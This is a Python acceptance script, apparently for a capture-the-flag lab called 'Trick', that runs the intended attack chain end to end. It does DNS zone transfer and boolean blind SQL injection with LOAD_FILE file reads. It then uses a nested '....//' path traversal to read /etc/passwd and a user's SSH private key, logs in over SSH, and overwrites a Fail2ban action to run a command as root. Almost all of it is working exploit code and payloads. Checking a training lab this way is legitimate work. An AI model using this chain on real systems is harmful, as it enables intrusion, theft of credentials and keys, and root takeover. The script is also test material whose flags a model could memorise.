#!/usr/bin/env python3
import os
import re
import socket
import subprocess
import sys
import tempfile
import time
from urllib.parse import urlencode
from urllib.request import Request, urlopen

TARGET = os.environ.get("TARGET", "trick-target")
TARGET_IP = socket.gethostbyname(TARGET)
BASE = "http://" + TARGET_IP
DATABASE_FLAG = os.environ["EXPECTED_DATABASE_FLAG"]
FILE_FLAG = os.environ["EXPECTED_FILE_FLAG"]
USER_FLAG = os.environ["EXPECTED_USER_FLAG"]
ROOT_FLAG = os.environ["EXPECTED_ROOT_FLAG"]
TRICK_STAGE = os.environ.get("TRICK_STAGE", "service")
if TRICK_STAGE not in {"database", "file", "marketing", "service"}:
    raise SystemExit(f"unknown Trick acceptance stage: {TRICK_STAGE}")
KEY_PATH = "/tmp/trick-michael-id_rsa"

def run(args, *, timeout=20, check=True, capture=True):
    return subprocess.run(
        args,
        text=True,
        stdout=subprocess.PIPE if capture else subprocess.DEVNULL,
        stderr=subprocess.PIPE if capture else subprocess.DEVNULL,
        timeout=timeout,
        check=check,
    )

def http(host, path="/", data=None):
    headers = {"Host": host, "User-Agent": "trytopwn-independent-acceptance/1.0"}
    body = None
    if data is not None:
        body = urlencode(data).encode()
        headers["Content-Type"] = "application/x-www-form-urlencoded"
    request = Request(BASE + path, data=body, headers=headers)
    with urlopen(request, timeout=10) as response:
        return response.read().decode("utf-8", errors="replace")

def login_probe(username):
    return http(
        "preprod-payroll.trick.test",
        "/ajax.php?action=login",
        {"username": username, "password": "not-the-password"},
    ).strip()

def extract_blind(expression, expected):
    """Recover a 21-character TTP Flag through the real login Boolean oracle."""
    recovered = []
    for position in range(1, len(expected) + 1):
        low, high = 32, 126
        while low < high:
            middle = (low + high) // 2
            predicate = (
                "ASCII(SUBSTRING((" + expression + ")," +
                str(position) + ",1))>" + str(middle)
            )
            payload = "' OR IF(" + predicate + ",1,0)=1 -- -"
            if login_probe(payload) == "1":
                low = middle + 1
            else:
                high = middle
        recovered.append(chr(low))
    value = "".join(recovered)
    assert value == expected, f"blind SQL extraction mismatch: {value!r}"
    return value

def ssh(command, *, timeout=15, check=True):
    return run(
        [
            "ssh", "-i", KEY_PATH,
            "-o", "BatchMode=yes",
            "-o", "IdentitiesOnly=yes",
            "-o", "StrictHostKeyChecking=no",
            "-o", "UserKnownHostsFile=/dev/null",
            "-o", "ConnectTimeout=5",
            "michael@" + TARGET_IP,
            command,
        ],
        timeout=timeout,
        check=check,
    )

def main():
    print("== DNS reconnaissance ==")
    target_ip = TARGET_IP
    reverse = run(["dig", "-x", target_ip, "@" + target_ip, "+short"]).stdout.strip()
    assert reverse == "trick.test.", f"unexpected PTR: {reverse!r}"
    axfr = run(["dig", "axfr", "trick.test", "@" + target_ip]).stdout
    assert "preprod-payroll.trick.test." in axfr
    assert "preprod-marketing.trick.test." not in axfr
    print("PASS: real PTR response and transferable authoritative zone")

    print("== Virtual-host discovery ==")
    landing = http(target_ip, "/")
    payroll = http("preprod-payroll.trick.test", "/")
    assert "Coming Soon" in landing
    assert "Payroll Management System" in payroll
    print(f"PASS: initial HTTP entry uses literal target IP:80 ({target_ip})")
    print("PASS: default and AXFR-discovered payroll virtual hosts are distinct")

    # Ordinary authenticated workflows must operate on actual MariaDB records,
    # not just a fake admin dashboard reachable after a vulnerable login.
    from http.cookiejar import CookieJar
    from urllib.request import HTTPCookieProcessor, build_opener
    browser = build_opener(HTTPCookieProcessor(CookieJar()))
    def payroll_page(path, form=None):
        headers = {"Host": "preprod-payroll.trick.test"}
        payload = None if form is None else urlencode(form).encode()
        if payload is not None:
            headers["Content-Type"] = "application/x-www-form-urlencoded"
        req = Request(BASE + path, data=payload, headers=headers)
        with browser.open(req, timeout=8) as reply:
            return reply.geturl(), reply.read().decode("utf-8", errors="replace")
    _, valid_login = payroll_page("/ajax.php?action=login", {"username": "Enemigosss", "password": "SuperGucciRainbowCake"})
    assert valid_login.strip() == "1", "Ordinary payroll login failed"
    _, dashboard = payroll_page("/dashboard.php")
    assert "Payroll overview" in dashboard and "12" in dashboard and "Pending reviews" in dashboard
    _, employees = payroll_page("/employees.php")
    assert "Employee directory" in employees and "Avery Cole" in employees and "Jordan Blake" in employees
    _, filtered = payroll_page("/employees.php?q=Avery")
    assert "Avery Cole" in filtered and "Jordan Blake" not in filtered, "Employee search is not connected to real data"
    _, payroll_list = payroll_page("/payroll.php")
    assert "November 2022 payroll" in payroll_list and "Pending" in payroll_list and "$" in payroll_list
    _, signed_out = payroll_page("/logout.php")
    assert "Sign in to your account" in signed_out, "Sign out did not return to login"
    _, session_after_logout = payroll_page("/dashboard.php")
    assert "Sign in to your account" in session_after_logout, "Payroll session survived sign out"
    print("PASS: real employee, payroll, search, statistics and logout workflows")



    print("== Real SQL injection and database FILE boundary ==")
    assert login_probe("not-a-real-user") == "3"
    assert login_probe("' OR 1=1 -- -") == "1"
    marker = "' OR IF(LOCATE('preprod-marketing.trick.test',LOAD_FILE('/etc/nginx/http.d/trick.conf'))>0,1,0)=1 -- -"
    assert login_probe(marker) == "1", "MariaDB FILE read did not expose the actual Nginx vhost config"
    # Recover the hidden vhost name through the same blind SQLi/FILE oracle;
    # do not hardcode it into the player path before the config has been read.
    marketing_host = extract_blind(
        "SUBSTRING_INDEX(SUBSTRING_INDEX(LOAD_FILE('/etc/nginx/http.d/trick.conf'),"
        "'server_name ',-1),';',1)",
        "preprod-marketing.trick.test",
    )
    marketing = http(marketing_host, "/")
    assert "Technology that moves your business forward" in marketing
    print("PASS: SQLi/FILE blind extraction discovered the Marketing vhost before it was accessed")
    negative = "' OR IF(LOCATE('not-a-vhost.invalid',LOAD_FILE('/etc/nginx/http.d/trick.conf'))>0,1,0)=1 -- -"
    assert login_probe(negative) == "3", "boolean false condition did not change the response"
    denied_key = "' OR IF(LOAD_FILE('/home/michael/.ssh/id_rsa') IS NULL,1,0)=1 -- -"
    assert login_probe(denied_key) == "1", "MariaDB should not be able to read Michael's mode-0600 private key"
    denied_user_flag = "' OR IF(LOAD_FILE('/home/michael/user.txt') IS NULL,1,0)=1 -- -"
    assert login_probe(denied_user_flag) == "1", "MariaDB FILE must not read Michael's User Flag before the Marketing stage"
    assert login_probe("' OR IF(1=1,1,0)=1 -- -") == "1", "Boolean IF oracle is not behaving as expected"
    assert login_probe("' OR IF((SELECT COUNT(*) FROM challenge_flags)>0,1,0)=1 -- -") == "1", "SQLi cannot read the Challenge Flag table"
    assert login_probe("' OR IF(ASCII(SUBSTRING((SELECT flag_value FROM challenge_flags WHERE flag_name='payroll'),1,1))=84,1,0)=1 -- -") == "1", "SQLi cannot read the first character of the database Flag"
    database_flag = extract_blind(
        "SELECT flag_value FROM challenge_flags WHERE flag_name='payroll'",
        DATABASE_FLAG,
    )
    assert database_flag == DATABASE_FLAG
    print("PASS: database Flag recovered")
    if TRICK_STAGE == "database":
        print("TRICK DATABASE CHALLENGE ACCEPTED", flush=True)
        return
    file_path_sql = "0x2f6574632f6e67696e782f61756469742f706179726f6c6c2d61756469742e747874"
    file_probe = "' OR IF(LENGTH(LOAD_FILE(" + file_path_sql + "))>0,1,0)=1 -- -"
    assert login_probe(file_probe) == "1", "MariaDB cannot read the baked File Disclosure Flag"
    file_flag = extract_blind(
        "TRIM(LOAD_FILE(" + file_path_sql + "))",
        FILE_FLAG,
    )
    assert file_flag == FILE_FLAG
    print("PASS: SQLi Boolean oracle extracted the real MariaDB Challenge Flag")
    print("PASS: LOAD_FILE extracted a separate Flag from a mysql-readable file")
    print("PASS: login SQLi, file-content inference and OS permission boundary")
    if TRICK_STAGE == "file":
        print("TRICK FILE DISCLOSURE CHALLENGE ACCEPTED", flush=True)
        return

    print("== Genuine PHP include traversal ==")
    passwd = http(
        "preprod-marketing.trick.test",
        "/index.php?" + urlencode({"page": "....//....//....//etc/passwd"}),
    )
    assert re.search(r"^michael:x:1001:", passwd, re.M), "nested traversal did not read the real /etc/passwd"
    status = http(
        "preprod-marketing.trick.test",
        "/index.php?" + urlencode({"page": "....//....//....//proc/self/status"}),
    )
    uid = re.search(r"^Uid:\s+(\d+)", status, re.M)
    assert uid and uid.group(1) == "1001", f"marketing PHP-FPM is not running as michael: {uid.group(0) if uid else 'Uid missing'}"
    private_key = http(
        "preprod-marketing.trick.test",
        "/index.php?" + urlencode({"page": "....//....//....//home/michael/.ssh/id_rsa"}),
    )
    assert "BEGIN OPENSSH PRIVATE KEY" in private_key
    user_flag_lfi = http(
        "preprod-marketing.trick.test",
        "/index.php?" + urlencode({"page": "....//....//....//home/michael/user.txt"}),
    )
    assert USER_FLAG in user_flag_lfi, "the Marketing LFI should expose the User Flag as the michael PHP-FPM pool"
    root_flag_lfi = http(
        "preprod-marketing.trick.test",
        "/index.php?" + urlencode({"page": "....//....//....//root/root.txt"}),
    )
    assert ROOT_FLAG not in root_flag_lfi, "the michael PHP-FPM pool must not read the Root Flag"
    print("PASS: Marketing PHP-FPM as michael can read the User Flag through the intended LFI")
    with open(KEY_PATH, "w", encoding="utf-8") as handle:
        handle.write(private_key.strip() + "\n")
    os.chmod(KEY_PATH, 0o600)
    print("PASS: one-pass ../ removal is bypassed; PHP-FPM as michael reads the real SSH key")

    print("== SSH foothold and Fail2ban configuration ==")
    identity = ssh("id").stdout
    assert "uid=1001(michael)" in identity and "security" in identity
    actual_user_flag = ssh("cat /home/michael/user.txt").stdout.strip()
    assert actual_user_flag == USER_FLAG
    denied_root_flag = ssh("test -r /root/root.txt", check=False)
    assert denied_root_flag.returncode != 0, "michael must not read the Root Flag before Fail2ban escalation"
    if TRICK_STAGE == "marketing":
        print("TRICK MARKETING ACCESS CHALLENGE ACCEPTED", flush=True)
        return
    sudo_list = ssh("sudo -n -l").stdout
    assert "/etc/init.d/fail2ban restart" in sudo_list
    permissions = ssh(
        "id; ls -ld /etc/fail2ban/action.d; ls -l /etc/fail2ban/action.d/iptables-multiport.conf; "
        "if test -w /etc/fail2ban/action.d; then echo DIR_WRITABLE; else echo DIR_NOT_WRITABLE; fi; "
        "if test -w /etc/fail2ban/action.d/iptables-multiport.conf; then echo FILE_WRITABLE; else echo FILE_NOT_WRITABLE; fi; "
        "grep -n 'before = iptables.conf' /etc/fail2ban/action.d/iptables-multiport.conf; "
        "grep -n 'type = multiport' /etc/fail2ban/action.d/iptables-multiport.conf",
        check=False,
    )
    print(permissions.stdout)
    assert "DIR_WRITABLE" in permissions.stdout, "michael cannot write to the action directory"
    assert "FILE_NOT_WRITABLE" in permissions.stdout, "the existing action file must remain root-owned"
    assert "before = iptables.conf" in permissions.stdout and "type = multiport" in permissions.stdout, "real Fail2ban multiport include missing"
    print("PASS: SSH as michael, User Flag, group-writable action directory and narrowly scoped sudo rule")

    print("== Real Fail2ban action execution as root ==")
    replace_action = (
        "set -eu; "
        "printf '%s\\n' '[INCLUDES]' 'before = iptables.conf' '' '[Definition]' "
        "'type = multiport' "
        "'actionban = cp /root/root.txt /tmp/root.txt; chmod 0644 /tmp/root.txt' "
        "> /tmp/iptables-multiport.conf; "
        "rm /etc/fail2ban/action.d/iptables-multiport.conf; "
        "cp /tmp/iptables-multiport.conf /etc/fail2ban/action.d/iptables-multiport.conf; "
        "sudo /etc/init.d/fail2ban restart"
    )
    restarted = ssh(replace_action, timeout=25)
    assert restarted.returncode == 0, restarted.stderr

    # Keep the same source IP for all failed logins so the real sshd jail bans it.
    for _ in range(4):
        run(
            [
                "sshpass", "-p", "definitely-wrong-password",
                "ssh",
                "-o", "PreferredAuthentications=password",
                "-o", "PubkeyAuthentication=no",
                "-o", "NumberOfPasswordPrompts=1",
                "-o", "StrictHostKeyChecking=no",
                "-o", "UserKnownHostsFile=/dev/null",
                "-o", "ConnectTimeout=4",
                "michael@" + TARGET,
                "true",
            ],
            timeout=8,
            check=False,
        )

    time.sleep(18)  # jail bantime is 15 seconds; reconnect after the real ban expires.
    root_flag = None
    last_error = ""
    for _ in range(8):
        try:
            result = ssh("cat /tmp/root.txt", timeout=8, check=False)
            if result.returncode == 0:
                root_flag = result.stdout.strip()
                break
            last_error = result.stderr
        except Exception as error:
            last_error = str(error)
        time.sleep(2)
    assert root_flag == ROOT_FLAG, f"Fail2ban action did not disclose the real Root Flag: {last_error}"
    print("PASS: modified real iptables-multiport action ran as root and exposed the Root Flag")
    if TRICK_STAGE == "service":
        print("TRICK SERVICE RECOVERY CHALLENGE ACCEPTED", flush=True)

    print("PASS: complete DNS -> SQLi/FILE -> nested PHP LFI -> SSH -> Fail2ban root-action chain")

if __name__ == "__main__":
    try:
        main()
    except Exception as error:
        print(f"FAIL: {error}", file=sys.stderr)
        raise
